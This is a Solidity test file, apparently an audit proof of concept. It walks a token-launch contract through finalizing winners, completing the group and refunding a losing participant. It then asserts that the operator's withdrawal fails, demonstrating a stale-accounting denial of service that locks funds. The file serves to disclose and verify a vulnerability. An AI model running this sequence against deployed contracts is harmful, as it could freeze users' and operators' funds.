// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_455_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();

        bytes32[] memory ids = new bytes32[](2);
        ids[0] = bytes32("part1");
        ids[1] = bytes32("part2");
        address[] memory users = new address[](2);
        users[0] = user1;
        users[1] = user2;
        _setupParticipations(ids, users);

        bytes32[] memory winners = new bytes32[](1);
        winners[0] = ids[0];
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        ClaimRefundRequest memory refundReq = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: ids[1],
            userId: bytes32(uint256(2)),
            userAddress: user2,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(refundReq));
        vm.prank(user2);
        launch.claimRefund(refundReq, sig);

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        vm.prank(testWithdrawalAddress);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(launch.withdraw.selector, address(currency), withdrawable)
        );
        assertFalse(ok, "withdraw succeeded; no stale accounting DoS");
    }
}
